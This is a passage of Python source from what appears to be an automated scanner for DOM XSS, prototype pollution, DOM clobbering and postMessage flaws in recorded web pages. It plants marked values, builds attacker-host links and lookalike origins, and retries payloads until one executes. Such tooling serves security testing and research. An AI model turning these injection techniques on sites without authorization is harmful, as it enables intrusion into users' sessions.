                if not push and (WORDING.search(path) or WORDING.search(key)):
                    wording.append(self.source("a", "wording", f"{key} -> {path}", put, endpoint=key, field=path, gap=value[:80] if GAP.search(value) else ""))
                    continue
                s = self.source("a", "pushed" if push else "api-field", f"{key} -> {shown}", put, endpoint=key, field=path)
                (first if " " in value.strip() else picks if DECIDES.fullmatch(name) or path.endswith("[]") else first if TEXTY.search(name) else rest).append(s)
        for e in self.rec.entries:
            if not (e.body and is_xml(e)):
                continue
            for path, value in xml_fields(e.text)[1]:
                key = response_key(e)
                if (key, path) in seen:
                    continue
                seen.add((key, path))

                def put(plan, text, replace, at=(key, path)):
                    plan.fields[at] = text
                    plan.replace = plan.replace or replace
                s = self.source("a", "api-field", f"{key} -> {path}", put, endpoint=key, field=path)
                (first if " " in value.strip() or TEXTY.search(re.split(r"[/@]", path)[-1]) else rest).append(s)
        for key, paths in self.fields_read().items():     # answers we never saw: every field is a guess
            for path in sorted(paths):
                if any(p.startswith((path + ".", path + "[]")) for p in paths):
                    continue

                def put(plan, text, replace, at=(key, path)):
                    plan.fields[at] = text
                first.append(self.source("a", "api-field", f"{key} -> {path}", put, endpoint=key, field=path, invented=key))
        return first, rest, picks, wording

    def unset(self) -> dict[str, tuple[str, dict]]:
        """Every name pollution could supply: name -> (what the page looked for it on, the read). A missing global, or a missing
        property of ``document`` or an element, is looked up on Object.prototype just like a missing option is."""
        out: dict[str, tuple[str, dict]] = {}
        for kind, on in (("option", ""), ("global", "window"), ("document", "document"), ("element", "an element")):
            for name, e in self.learned.get(kind, {}).items():
                if name not in NEVER:
                    out.setdefault(name, (on, e))
        return out

    def option_sources(self, deep: bool = False) -> list[Source]:
        """``deep`` ones live inside another option (``layout.introHtml``), so the two are never planted together."""
        out = []
        for name, (on, e) in ({n: ("", e) for n, e in self.learned.get("deep", {}).items()} if deep else self.unset()).items():
            def put(plan, text, _replace, name=name):
                plan.pollute.append((name, text))
            out.append(self.source("o", "proto-gadget", name, put, read_at=e.get("stack", ""), read_on=on, beside=e.get("own", []), invented=e.get("invented", "")))
        # Names read by one file break together, so keep them together, the site's own code first.
        def order(s):
            at = re.search(r"https?://([^/\s:]+)[^\s?#]*", s.note["read_at"].split("\n")[0])
            where = at.group(0) if at else ""
            library = bool(at) and (not at.group(1).endswith(self.rp.site) or bool(LIBRARY.search(where)))
            return library, re.sub(r"[:\d]+\)?$", "", where), not SINKY.search(s.label)
        return sorted(out, key=order)

    def clobber_sources(self, names: list[str], *, document: bool = False, web: bool = False) -> list[Source]:
        """``web`` gives them an ordinary address, for code that builds other addresses from it. ``cid:`` keeps our text readable."""
        out = []
        for full in names:
            name, _, prop = full.partition(".")

            def put(plan, text, _replace, name=name, prop=prop):
                value = htmllib.escape(text if re.match(r"(?:[a-z]+:|//)", text) else f"https://{ATTACKER}/{text}/" if web else "cid:" + text, quote=True)
                if document:
                    plan.markup += f'<img class=zqplant0 name="{name}" src="{value}">'
                elif prop:
                    plan.markup += f'<a class=zqplant0 id="{name}"></a><a class=zqplant0 id="{name}" name="{prop}" href="{value}"></a>'
                else:
                    plan.markup += f'<a class=zqplant0 id="{name}" href="{value}"></a>'
            out.append(self.source("c", "clobber", ("document." if document else "window.") + full, put))
        return out

    def shapes(self) -> dict[str, tuple[str, dict]]:
        """The simplest element that matches each selector the page's code uses."""
        shapes: dict[str, tuple[str, dict]] = {}
        for sel in self.learned.get("selector", {}):
            for part in sel.split(","):
                last = re.split(r"[\s>+~]+", re.sub(r":(?:not|is|where|has)\([^)]*\)|::?[\w-]+", "", part).strip())[-1]
                m = re.fullmatch(r"([a-z][\w-]*)?((?:#[\w-]+|\.[\w-]+|\[[^\]]+\])*)", last, re.I)
                if not m or not m.group(2) or (m.group(1) or "").lower() in ("html", "body", "head", "script", "style", "link", "meta", "iframe"):
                    continue
                fixed: dict[str, str] = {}
                for bit in re.findall(r"#[\w-]+|\.[\w-]+|\[[^\]]+\]", m.group(2)):
                    if bit[0] == "#":
                        fixed["id"] = bit[1:]
                    elif bit[0] == ".":
                        fixed["class"] = (fixed.get("class", "") + " " + bit[1:]).strip()
                    else:
                        a = re.match(r"\[\s*([\w:.-]+)\s*(?:[~|^$*]?=\s*[\"']?([^\"'\]]*))?", bit)
                        if a:
                            fixed[a.group(1).lower()] = a.group(2) if a.group(2) is not None else ""
                shapes[last] = (m.group(1) or "div", fixed)
        # Code that finds its elements without a selector still says which tag it read the attribute from.
        for read in self.learned.get("tag", {}):
            tag, _, attr = read.partition(" ")
            if re.fullmatch(r"[a-z][\w-]*", tag) and re.fullmatch(r"[\w:.-]+", attr) and tag not in ("html", "body", "head"):
                shapes.setdefault(f"{tag}[{attr}]", (tag, {attr: ""}))
        return shapes

    async def markup(self) -> None:
        """Plant bare elements to learn which attributes their code reads, then fill those in."""
        shapes = self.shapes()
        bare = [f"<{tag}" + "".join(f' {k}="{htmllib.escape(v, quote=True)}"' for k, v in fixed.items()) + ">zq</" + tag + ">" for tag, fixed in shapes.values()]
        if bare:
            await self.go(Plan(markup="".join(bare), click=True))
        # Some elements upset the page just by being there. Find those first, on their own.
        plain = {sel: Source("markup-gadget", sel, lambda plan, _t, _r, html=html: setattr(plan, "markup", plan.markup + html), f"zqb{i}x")
                 for i, (sel, html) in enumerate(zip(shapes, bare))}
        before = len(self.unstable)
        await self.sweep("elements the page looks for", list(plain.values()), chunk=len(plain) or 1)
        upset = {u.partition(": ")[2] for u in self.unstable[before:]}
        # querySelector only sees the first match, so begin with one element per selector that has every attribute.
        # Code that picks one attribute over another needs them apart, so do that next.
        everything = self.markup_sources(shapes, joined=True)
        await self.sweep("  what their attributes feed", [s for s in everything if s.note["selector"] not in upset], chunk=1500, twice=False)
        reached = {self.sources[k[0]].label for k in self.hits if self.sources[k[0]].niche == "markup-gadget"}
        everything = self.markup_sources(shapes)
        await self.sweep("  the same, one at a time", [s for s in everything if s.note["selector"] not in upset and s.label not in reached], chunk=1500, twice=False)
        for sel in sorted(upset):
            await self.sweep(f"  {sel[:28]} (upsets the page)", [s for s in everything if s.note["selector"] == sel], chunk=1500, split=False)

    def markup_sources(self, shapes: dict[str, tuple[str, dict]], joined: bool = False) -> list[Source]:
        attrs = [a for a in self.learned.get("attr", {}) if re.fullmatch(r"[\w:.-]+", a)]
        out = []
        for sel, (tag, fixed) in shapes.items():
            for attr in [*attrs, *(a for a, v in fixed.items() if not v and a.startswith("data-") and a not in attrs), "(text)"]:
                if fixed.get(attr):
                    continue

                def put(plan, text, _replace, sel=sel, tag=tag, fixed=fixed, attr=attr):
                    key = sel if joined else f"{sel} {attr}"
                    _, attrs, inner = plan.elements.get(key, (tag, dict(fixed), ""))
                    plan.elements[key] = (tag, attrs if attr == "(text)" else {**attrs, attr: text}, text if attr == "(text)" else inner)
                out.append(self.source("d", "markup-gadget", f"{sel} {attr}", put, selector=sel, attribute=attr))
        return out

    def storage_sources(self) -> list[Source]:
        out = []
        for area in ("local", "session"):
            for key in self.learned.get(area, {}):
                now = self.rec.storage[area].get(key)
                try:
                    data = json.loads(now) if now else None
                except ValueError:
                    data = None
                paths = [p for p, _ in leaves(data)] if isinstance(data, (dict, list)) else [""]
                for path in dict.fromkeys(paths):
                    def put(plan, text, _replace, area=area, key=key, path=path, data=data):
                        from .replay import marked
                        store = getattr(plan, area)
                        so_far = json.loads(store[key]) if path and key in store else data
                        store[key] = json.dumps(marked(so_far, {path: text}, True)) if path else text
                    out.append(self.source("s", "storage", f"{area}Storage[{key!r}]" + (f".{path}" if path else ""), put))
        if self.learned.get("cookie"):
            names = {n for body in [self.rec.document.text, *self.rec.scripts().values()] for n in COOKIE_NAME.findall(body)}
            for name in sorted(names | set(self.learned.get("cookie-name", {}))):
                def put(plan, text, _replace, name=name):     # only ; ends a cookie, everything else is kept as is
                    plan.cookies.append(f"{name}={text.replace(';', '%3B')}")
                out.append(self.source("s", "storage", f"cookie {name}", put))
        return out

    # ------------------------------------------------------------------ the stages
    async def run(self, saved: Callable[[], None] = lambda: None) -> list[Signal]:
        """Every stage proves its own hits, then ``saved`` is called, so a run cut short keeps what it found."""
        self.say(f"[*] replaying {self.where} (offline, {len(self.rec.entries)} recorded responses)")
        await self.learn()
        first, rest, picks, wording = self.field_sources()
        stages: list[tuple[str, Callable]] = [("link values", self.links), ("pollution", self.pollution_writers),
            ("server fields", lambda: self.sweep("server fields (free text)", first, chunk=60)),
            ("messages", self.messages), ("frames", self.frames), ("what it tells other windows", self.leaks), ("ambient", self.ambient), ("storage", lambda: self.sweep("browser storage", self.storage_sources(), chunk=30)),
            ("clobbering", self.clobber), ("markup", self.markup),
            ("server ids and urls", lambda: self.sweep("server fields (ids, urls)", rest, chunk=40)),
            ("server fields that pick a branch", lambda: self.sweep("server fields (types, states)", picks, chunk=8)),
            ("the site's own wording", lambda: self.sweep("the site's own wording", wording, chunk=200)),
            ("the app around the page", self.in_app), ("unset options", self.options), ("chains", self.chains)]
        self.not_run = [name for name, _ in stages]
        for card, seen, where, evidence in passive.check(self.rec):
            self.add(Signal(card, seen, "lead", where, evidence=evidence))
        self.page_facts()
        saved()
        for name, stage in stages:
            await stage()
            self.add_writers()
            await self.prove()
            self.not_run.remove(name)
            self.combine()
            saved()
        return self.ranked()

    def bridges(self) -> dict[str, str]:
        """The app objects this page's code asks for, and which kind of app has them."""
        code = "\n".join([self.rec.document.text, *self.rec.scripts().values()])
        found = {name: app for name, app in APP_BRIDGES.items() if re.search(r"(?<![\w$])" + re.escape(name).replace(r"\.", r"\s*(?:\?\.|\.)\s*") + r"(?![\w$])", code)}
        for name in dict.fromkeys(APP_OBJECT.findall(code)):
            if name not in found and not re.search(rf"(?:\b(?:var|let|const|function|class)\s+{re.escape(name)}\b|(?<![\w$]){re.escape(name)}\s*=[^=])", code):
                found[name] = "the app that shows this page"
        return found

    async def in_app(self) -> None:
        """Pretend to be the app that shows this page: its bridge object exists, so the code that talks to it runs."""
        found = self.bridges()
        if not found:
            return
        import asyncio
        before = {(h.source.label, h.kind, h.sink) for h in self.hits.values()}
        known = set(self.hits)

        def inside(s: Source) -> Source:
            def put(plan, text, replace, s=s):
                s.put(plan, text, replace)
                plan.bridge = list(found)
            return self.source(re.match(r"zq([a-z])", s.mark).group(1), s.niche, s.label, put, **s.note, in_app=sorted(set(found.values())))
        groups = [(what, [inside(s) for s in group], chunk) for what, group, chunk in self.url_sources()]
        fields, _, _, wording = self.field_sources()
        groups += [("server fields", [inside(s) for s in fields], 60), ("the site's own wording", [inside(s) for s in wording], 200)]
        groups.append(("browser storage", [inside(s) for s in self.storage_sources()], 40))
        await asyncio.gather(*(self.sweep(f"{what}, inside the app", group, chunk=chunk, base=lambda: Plan(click=True, bridge=list(found))) for what, group, chunk in groups if group))
        for key in set(self.hits) - known:          # the same thing without the app is the better lead
            h = self.hits[key]
            if (h.source.label, h.kind, h.sink) in before:
                del self.hits[key]

    async def options(self) -> None:
        def calm(plan):
            plan.pollute.extend([("zqcalm1", "zqcalm<zqi>"), ("zqcalm2", "zqcalm<zqi>")])
        import asyncio
        names = [n for n in self.unset() if n not in MODULES]
        if names:       # an option can hold more options, and code only asks for those once it has the first one
            await asyncio.gather(*(self.go(Plan(click=True, deep=names[i:i + 40])) for i in range(0, len(names), 40)))
        await self.built_in()
        await self.sweep("options inside options", self.option_sources(deep=True), chunk=25, control=calm)
        sources = self.option_sources()
        await self.sweep("unset options", sources, chunk=25, control=calm)
        # A polluted name shows up in every for...in loop, and some loops crash on it before the
        # option is used. That hides a good sink, so look again with names those loops can't see.
        reached, broken = {k[0] for k in self.hits}, {u.partition(": ")[2] for u in self.unstable}
        alone = await self.go(Plan(click=True, pollute=[("zqcalm1", "zqcalm<zqi>")]))
        always = self.fresh_errors(alone)
        hidden = [s for s in sources if s.mark not in reached and (always or s.label in broken)]
        if not hidden:
            return
        again = []
        for s in hidden:
            def put(plan, text, replace, s=s):
                s.put(plan, text, replace)
                plan.unseen = True
            again.append(self.source("o", "proto-gadget", s.label, put, **s.note, crash=True))
        await self.sweep("  the same, if loops didn't see them", again, chunk=25, twice=False, control=calm, base=lambda: Plan(click=True, unseen=True))
        for s in again:
            if any(k[0] == s.mark for k in self.hits):      # what stops it when it's planted the way a link would
                plan = Plan(click=True)
                next(x for x in hidden if x.label == s.label).put(plan, self.tag(s), False)
                stop = next(iter(self.fresh_errors(await self.go(plan))), None)
                s.note["crash"] = f"{stop['message']}, at {(stop.get('stack') or 'an unknown line').splitlines()[0]}" if stop else "no error was seen, so compare the two runs by hand"

    async def built_in(self) -> None:
        """Options the browser's own functions read. The page's code never names them, so no trap sees them."""
        for name, by, how in (("value", "Object.defineProperty with no value of its own", False), ("headers.x-zq", "fetch() with options but no headers", True)):
            if how and not any(not w.numeric and not w.note.get("guarded") for w in self.writers):
                continue        # nearly every page has this one, so it only matters where something pollutes
            def put(plan, text, _replace, name=name):
                plan.pollute.append((name, text))
            s = self.source("o", "proto-gadget", name, put, read_at="", read_by=by)
            plan = Plan(click=True)
            put(plan, self.tag(s) if name == "value" else s.mark, False)
            self.note(await self.go(plan))

    async def links(self) -> None:
        await self.guess_names()
        import asyncio
        await asyncio.gather(*(self.sweep(what, group, chunk=chunk) for what, group, chunk in self.url_sources()))

    async def pollution_writers(self) -> None:
        """Every known way to spell a prototype key, all in one link per position in the address."""
        import asyncio
        shapes = [shape.replace("NAME", name) for name in ("zqpolluted", "7331") for shape in FORMS]
        leads = ["#", "#?", "#!?", "#/?", "?"]
        if self.routed:
            leads.append(f"#{self.fragment}{'&' if '=' in self.fragment or '?' in self.fragment else '?'}")
        both = "&".join(f"{shape}=zqform{i}" for i, shape in enumerate(shapes))
        got = await asyncio.gather(*(self.go(Plan(url=self.spelled(lead, both), click=True)) for lead in leads))
        busy = {lead: len({r.split("?")[0] for r in g.unanswered}) + g.answered for lead, g in zip(leads, got)}
        found: dict[str, list[tuple[str, str, dict]]] = {}
        for lead, g in zip(leads, got):
            for e in g.of("polluted"):
                form = re.search(r"zqform(\d)", e["value"])
                shape = shapes[int(form.group(1))] if form else e["name"]
                found.setdefault(e["stack"].split("\n")[0], []).append((lead, shape.replace(e["name"], "NAME"), e))
        for forms in found.values():            # one parser is one signal, however many spellings it takes
            named = [f for f in forms if f[2]["name"] == "zqpolluted"]
            # Some addresses make the page do more, like load the view the hash names. Prefer those: the code that trips over the name runs there.
            lead, shape, e = max(named or forms, key=lambda f: busy[f[0]])

            def put(plan, name, text, lead=lead, shape=shape):
                plan.url = self.spelled(lead, f"{spelled_name(shape, name)}={quote(text, safe='')}")
            self.writers.append(Writer(f"{lead}{shape}=V", put, e, "one-click", not named, sorted({x + y for x, y, _ in named or forms} - {lead + shape})))
        if self.locked and not found:       # Object.prototype is shut. A list inside the parsed value has a prototype of its own
            def spell(plan, name, text, lead):
                plan.url = self.spelled(lead, f"zqa[]=1&zqa[__proto__][{name}]={quote(text, safe='')}")
            plans = {lead: Plan(click=True) for lead in leads}
            for lead, plan in plans.items():
                spell(plan, "zqpolluted", "zqlist", lead)
            for lead, g in zip(plans, await asyncio.gather(*(self.go(p) for p in plans.values()))):
                if e := next(iter(g.of("polluted-list")), None):
                    self.add(Signal("proto-writer", f"{lead}a[]=1&a[__proto__][NAME]=V sets Array.prototype, while the page keeps Object.prototype shut", "reaches", self.where, f"{lead}a[]=1&a[__proto__][NAME]=V", "Array.prototype",
                                    {"stack": e["stack"], "lists_only": True}))
                    break
        self.say(f"  {'pollution from the link':<34} {len(shapes) * len(leads):>5} tried  {len(leads):>3} replays  {len(self.writers):>3} parsers pollute the prototype")
        await self.quiet_writers()

    async def quiet_writers(self) -> None:
        """Pollution that no link shows: merged API JSON, saved settings, form field names, JSON inside a parameter."""
        import asyncio
        doors: list[Writer] = []

        def door(how, put, needs):
            doors.append(Writer(how, put, {}, needs))
        for key in dict.fromkeys([*(response_key(e) for e in self.rec.entries if e.body and "javascript" not in e.mime and isinstance(e.json(), (dict, list))),
                                  *(k for k, _ in json_tags(self.rec.document.text))]):
            door(f"JSON from {key}", lambda plan, name, text, key=key: plan.poison.__setitem__(key, (name, text)), "own-account")
        for area in ("local", "session"):
            for item, now in self.rec.storage[area].items():
                try:
                    data = json.loads(now)
                except (ValueError, TypeError):
                    continue
                if isinstance(data, dict):
                    door(f"{area}Storage[{item!r}]", lambda plan, name, text, area=area, item=item, data=data:
                         getattr(plan, area).__setitem__(item, json.dumps(poisoned(data, name, text))), "cookie-write")
        for shape in FORMS:
            door(f"form field named {shape}", lambda plan, name, text, shape=shape: plan.form_names.append((spelled_name(shape, name), text)), "html-injection")
        names = [n for n in dict.fromkeys([*self.learned.get("param", {}), *dict(parse_qsl(urlsplit(self.rec.url).query))]) if n not in ("zqseed", "zqpolluted", "7331")]
        for param in names:
            def put(plan, name, text, param=param):
                at = urlsplit(plan.url or self.link())
                q = {**dict(parse_qsl(at.query, keep_blank_values=True)), param: json.dumps(poisoned({}, name, text))}
                plan.url = urlunsplit((at.scheme, at.netloc, at.path, urlencode(q, quote_via=quote), at.fragment))
            door(f"JSON in ?{param}=", put, "one-click")
        kinds: dict[str, list[tuple[int, Writer]]] = {}
        for i, w in enumerate(doors):
            kinds.setdefault(w.how.split(" ")[0].split("[")[0] + w.needs, []).append((i, w))

        async def one(group):
            plan = Plan(click=True)
            for i, w in group:
                w.put(plan, "zqpolluted", f"zqdoor{i}x")
            return (await self.go(plan)).of("polluted")
        seen: set[tuple[str, str]] = set()
        before = len(self.writers)
        for events in await asyncio.gather(*(one(g) for g in kinds.values())):
            for e in events:
                n = re.search(r"zqdoor(\d+)x", e["value"])
                if n and (doors[int(n.group(1))].how, e["stack"].split("\n")[0]) not in seen:
                    w = doors[int(n.group(1))]
                    seen.add((w.how, e["stack"].split("\n")[0]))
                    if not any(x.how == w.how for x in self.writers):
                        self.writers.append(Writer(w.how, w.put, e, w.needs))
        self.say(f"  {'pollution from data and forms':<34} {len(doors):>5} tried  {len(kinds):>3} replays  {len(self.writers) - before:>3} pollute the prototype")

    async def clobber(self) -> None:
        names = [n for n in self.learned.get("global", {}) if n not in NEVER]
        # A trap on the same name would hide the planted element, so trap everything but those.
        others = [w for w in self.learned.get("option", {}) if w not in names]
        others += [w for w in self.words() if w not in names and w not in self.learned.get("option", {})]
        await self.sweep("missing globals", self.clobber_sources(names), chunk=40, control=lambda plan: None, base=lambda: Plan(click=True, traps=others[:TRAPS_PER_RUN]))
        inner = [n for n in self.learned.get("nested", {}) if n.partition(".")[2] not in NEVER]
        await self.sweep("missing globals, one level down", self.clobber_sources(inner), chunk=40)
        on_document = [*self.learned.get("document", {}), "currentScript"]
        await self.sweep("missing document properties", self.clobber_sources(on_document, document=True), chunk=20)
        reached = {self.sources[k[0]].label for k in self.hits if self.sources[k[0]].niche == "clobber"}
        again = [*self.clobber_sources([*names, *inner], web=True), *self.clobber_sources(on_document, document=True, web=True)]
        await self.sweep("  the same, as a web address", [s for s in again if s.label not in reached], chunk=40, twice=False, control=lambda plan: None, base=lambda: Plan(click=True, traps=others[:TRAPS_PER_RUN]))

    async def ambient(self) -> None:
        def name(plan, text, _r):
            plan.window_name = text

        def referrer(plan, text, _r):
            plan.referrer = f"https://{ATTACKER}/" + quote(text, safe=KEEP["path"] + "/")

        def typed(plan, text, _r):
            plan.typed = text

        def paste(plan, text, _r):
            plan.paste = text

        def filename(plan, text, _r):
            plan.filename = text + ".png"
        import asyncio
        await asyncio.gather(self.sweep("window name, referrer", [self.source("n", "window-name", "window.name", name),
                                                   self.source("n", "window-name", "document.referrer", referrer)], chunk=1),
            self.sweep("paste and drop", [self.source("v", "paste", "pasted HTML", paste)], chunk=1),
            self.sweep("typed text", [self.source("t", "typed", "text typed into the page", typed)], chunk=1),
            self.sweep("file name", [self.source("f", "filename", "chosen file's name", filename)], chunk=1))

    def code_around(self, src: str) -> str:
        """The handler with the code next to it, where its helpers and its list of allowed hosts usually are."""
        for body in [*self.rec.scripts().values(), self.rec.document.text]:
            at = body.find(src[:160])
            if at >= 0:
                return body[max(0, at - 3000):at + len(src) + 3000]
        return src

    def near_literals(self, src: str) -> list[str]:
        """Strings the handler and the code around it use: message types, actions, allowed hosts."""
        found = Counter(next(g for g in m if g) for m in LITERAL.findall(self.code_around(src)) if any(m))
        inside = {next(g for g in m if g) for m in LITERAL.findall(src) if any(m)}
        return sorted((w for w in found if re.fullmatch(r"[\w:./@*?!-]{1,60}", w)), key=lambda w: w not in inside)

    async def messages(self, handlers: dict[int, dict] | None = None) -> None:
        """Grow the messages each handler accepts. ``handlers`` given: only those, on ports the page hands to whoever framed or opened it."""
        handed = handlers is not None
        handlers = self.handlers if handlers is None else handlers
        if not handlers:
            self.say(f"  {'window messages':<34}     0 handlers")
            return
        own = "{0.scheme}://{0.netloc}".format(urlsplit(self.rec.url))
        lits, alike, near = {}, {}, {}
        for i, h in handlers.items():
            words = self.near_literals(h["src"])
            hosts = {re.sub(r"^https?://", "", w).strip("/*.") for w in words if re.fullmatch(r"(?:https?://)?[\w*-]*\.?[\w-]+\.[a-z]{2,}/?", w)} | {self.host}
            hosts |= {m.lower() for m in re.findall(rf"(?:[\w-]+\.)+{TLD}\b", h["src"].replace("\\", ""))}   # also inside a regex
            lits[i] = [w for w in words if not re.match(r"https?://", w)][:40]
            alike[i] = [o for host in sorted(hosts) for o in (f"https://{host}.{ATTACKER}", f"https://zq{host}", f"https://{host.replace('.', 'z', 1)}", f"http://{host}")] + ["null"]
            near[i] = self.code_around(h["src"])
        plan = Plan(messages={"literals": lits, "lookalikes": alike, "near": near, "origins": [f"https://{ATTACKER}", own], "budget": 400, "handed": handed}, watched=handed)
        self.rp.longest += 30
        got = await self.go(plan)
        self.rp.longest -= 30
        sent = {m: e for e in got.of("message") for m in e["marks"]}
        again = {e["mark"]: e["times"] for e in got.of("message-again")}
        reached: dict[tuple, list] = {}
        attacker, framed, opened = f"https://{ATTACKER}", passive.frameable(self.rec.document), passive.openable(self.rec.document)

        def line(e) -> dict:
            """How the other end of a private line gets into a stranger's hands."""
            via = e.get("via")
            if not via:
                return {}
            if "channel" in via:
                return {"line": f"BroadcastChannel {via['channel']!r}. Only pages on this origin can speak on it, so first find one that passes your text along"}
            if via.get("first"):
                return {"line": f"a port you send along: w.postMessage({via['first']['shape']}, '*', [c.port2]), then talk on c.port1. No origin is checked on a port"}
            return {"line": f"a port this page gives away with \"*\": take e.ports[0] from the message it sends its {e['seat']}, then talk on that"}

        def trust(e):
            kind, _, number = e["seat"].partition(":")
            seat = {"parent": "only from a page that frames this one", "top": "only from a page that frames this one", "opener": "only from the window that opened this one",
                    "frame": f"only from frame {number} inside this page, which a site that frames this page can point at itself",
                    "sandbox": "only when a sandboxed frame opens this page, which makes both origins \"null\""}.get(kind)
            origin = "any origin" if e["origin"] == attacker else "only its own origin" if e["origin"] == own else f"weak check, accepts {e['origin']}"
            shut = "its headers forbid framing" if kind in ("parent", "top", "frame") and not framed else "its opener policy cuts it off from windows that open it" if kind == "opener" and not opened \
                else "its headers forbid framing and cut it off from windows that open it" if not framed and not opened else ""
            return {"origin": (f"{seat}; {origin}" if seat else origin) + (f", but {shut}" if shut else ""),
                    **({"sandboxed": SANDBOXED} if kind == "sandbox" else {}),
                    "guarded": e["origin"] == own or bool(shut), "seat": e["seat"], "sent_from": e["origin"], **line(e), **({"via": e["via"]} if e.get("via") else {}), "handed": handed}

        def easiest(e):      # what a stranger can really do first; then any site before a weak check, any window before a certain one
            return trust(e)["guarded"], {attacker: 0, own: 2}.get(e["origin"], 1), SEATS.index(e["seat"].split(":")[0])
        for e in got.of("sink"):
            if e["mark"] in sent:
                msg = sent[e["mark"]]
                reached.setdefault((msg["handler"], e["kind"], e["name"]), []).append((msg, e))
        for (handler, kind, sink), ways in reached.items():
            msg, e = min(ways, key=lambda way: easiest(way[0]))

            def put(plan, text, _r, msg=msg, mark=e["mark"]):
                plan.send = {"handler": msg["handler"], "mode": msg["mode"], "origin": msg["origin"], "seat": msg["seat"], "spec": msg["spec"], "mark": mark, "text": text, "times": again.get(mark, 1), "via": msg.get("via")}
                plan.watched, plan.sandboxed = plan.watched or handed, msg["seat"] == "sandbox"
            s = Source("message", f"message to handler {handler}", put, e["mark"],
                       {**trust(msg), "shape": msg["shape"], "as": msg["mode"], "spec": msg["spec"], "mark": e["mark"], "copied": msg["spec"]["real"], "times": again.get(e["mark"], 0),
                        "handler": handlers.get(handler, {}).get("stack", "")})
            self.sources[s.mark] = s
            self.hits[(s.mark, kind, sink)] = Hit(s, kind, sink, e["html"], e)
        merges: dict[int, dict] = {}
        for e in got.of("polluted"):
            if "handler" in e:
                merges[e["handler"]] = min(merges.get(e["handler"], e), e, key=easiest)
        for handler, e in merges.items():
            def pollute(plan, name, text, e=e):
                data = re.sub(r'\{"zqpolluted":"zqmsg[\d_-]+"\}', lambda _m: json.dumps(dict([nested(name, text)])), e["shape"])
                plan.send = {"handler": e["handler"], "mode": e["mode"], "origin": e["origin"], "seat": e["seat"], "data": data, "via": e.get("via")}
                plan.watched, plan.sandboxed = plan.watched or handed, e["seat"] == "sandbox"
            self.writers.append(Writer(f"message to handler {handler}", pollute, e, "one-click", note={**trust(e), "shape": e["shape"], "as": e["mode"]}))
        for e in got.of("told"):
            self.told(e)
        summaries = [v for e in got.of("message-summary") for v in e["verdicts"]]
        self.stats["message_shapes_left"] = self.stats.get("message_shapes_left", 0) + sum(v["left"] for v in summaries)
        cut = sum(v["left"] for v in summaries)
        if not got.failed and not got.of("message-summary") and not got.of("handler-gone"):
            self.failed["the message test gave no answer"] += 1
        self.say(f"  {'ports it hands out' if handed else 'window messages':<34} {len(handlers):>5} handlers  {sum(v['spent'] for v in summaries)} messages  {len(reached):>3} reached a sink"
                 + (f"  {len(merges)} pollute the prototype" if merges else "") + (f"  ({cut} shapes left untried)" if cut else ""))

    async def frames(self) -> None:
        """A frame is a page with its own address, and the recording already holds it. Test its links, parsers and messages there."""
        import asyncio
        found = {e["url"]: e for e in [*self.base.of("frame"), *self.base.of("frame-handler")]}
        listens = {e["url"] for e in self.base.of("frame-handler")}
        todo, here = [], self.rec.url.split("#")[0]
        for url in found:
            host = urlsplit(url).hostname or ""
            if self.inside or host and not host.endswith(self.rp.site) or url.split("#")[0] == here:
                continue            # another site's code: a bug there runs there
            if not host:            # written by script (srcdoc, blob:), so it has no address to open
                self.frames_missed += [url] if url in listens else []
                continue
            try:
                rec = dataclasses.replace(self.rec, url=url)
                todo.append((url, Hunt(rec, self.rp.beside(rec), say=lambda _s: None, inside=True)))
            except CaptureError:            # its page was not recorded
                self.frames_missed.append(url)

        async def one(url, h):
            try:
                await h.learn()
                for stage in (h.links, h.pollution_writers, h.messages):
                    await stage()
                    h.add_writers()
                    await h.prove()
                if h.writers:
                    await h.options()
                    await h.prove()
                    await h.chains()
            except RuntimeError as exc:
                self.failed[f"a frame could not be replayed: {str(exc)[:80]}"] += 1
                self.frames_missed.append(url)
            self.rp.runs += h.rp.runs
            self.failed.update(h.failed)
            for s in h.signals.values():
                s.evidence["in_frame"] = f"this is the frame {url.split('?')[0]}; open that address itself"
                if found[url].get("sandboxed") and s.status in ("runs", "csp", "raw", "reaches"):
                    s.evidence["sandboxed"] = "it is sandboxed here, so script in this copy gets no cookies or storage. Opened by itself it does"
                self.add(s)
        await asyncio.gather(*(one(u, h) for u, h in todo))
        if todo or self.frames_missed:
            self.say(f"  {'frames, as pages of their own':<34} {len(todo):>5} tested  {len(self.frames_missed):>3} could not be")

    async def leaks(self) -> None:
        """Pretend a stranger framed or opened this page, and read what it tells them."""
        import asyncio
        plans = [Plan(click=True, watched=True)] + ([Plan(framed=True)] if passive.frameable(self.rec.document) else [])
        for got in await asyncio.gather(*(self.go(p) for p in plans)):
            for e in got.of("told"):
                self.told(e)
            if got.of("port-given") and (any(e["to"] == "opener" for e in got.of("port-given")) or passive.frameable(self.rec.document)):
                await self.messages({e["index"]: e for e in got.of("handler") if e.get("port") == "port"})

    def told(self, e: dict) -> None:
        """One message this page sent out. It matters when a stranger may read it and it holds something private."""
        own = "{0.scheme}://{0.netloc}".format(urlsplit(self.rec.url))
        if e["target"] != "*" and ATTACKER not in e["target"] or e.get("asker") == own:
            return
        secrets = private.names_in(e["data"])
        if not secrets or e["to"] in ("parent", "a page that frames it") and not passive.frameable(self.rec.document):
            return
        who = {"parent": "a page that frames it", "opener": "the page that opened it"}.get(e["to"], e["to"])
        who = "a window that asks for them" if who.startswith("whoever") else who
        ask = e["to"].removeprefix("whoever sent it ") if e["to"].startswith("whoever") else ""
        self.add(Signal("message-leak", f"it sends {', '.join(secrets[:4])} to {who}, whoever that is", "told", self.where, ", ".join(secrets[:4]), who,
                        {"said": e["data"][:600], "copied": True, "target": e["target"], "asked_with": ask, "from": e["from"], "stack": e.get("stack", "")}))

    # ------------------------------------------------------------------ proof
    async def attempt(self, s: Source, kind: str, *, csp: bool = True, quote: str = "") -> tuple[str | None, list[dict]]:
        """The first payload that runs, and the CSP blocks met on the way."""
        blocks = []
        if kind == "html" and (s.mark, csp) in self.asked:
            return self.asked[s.mark, csp]
        for text in payloads(kind, s.mark, quote):
            plan = Plan(click=True, csp=csp)
            s.put(plan, text, kind in ("url", "script-url"))
            got = await self.go(plan)
            if self.it_ran(got, s, text):
                return text, blocks
            blocks += self.new_blocks(got)
        return None, blocks

    def it_ran(self, got: Result, s: Source, text: str) -> bool:
        when = fired(got, s.mark)
        if when:
            self.fired[s.mark, text] = when
            edits = [e["edited"] for e in got.of("sink") if e["mark"] == s.mark and e.get("edited")]
            if edits:
                s.note["edited"] = edits[0]
        return bool(when)

    def new_blocks(self, got: Result) -> list[dict]:
        """CSP blocks the page doesn't have on its own. An inline one is kept: ours and the page's look the same."""
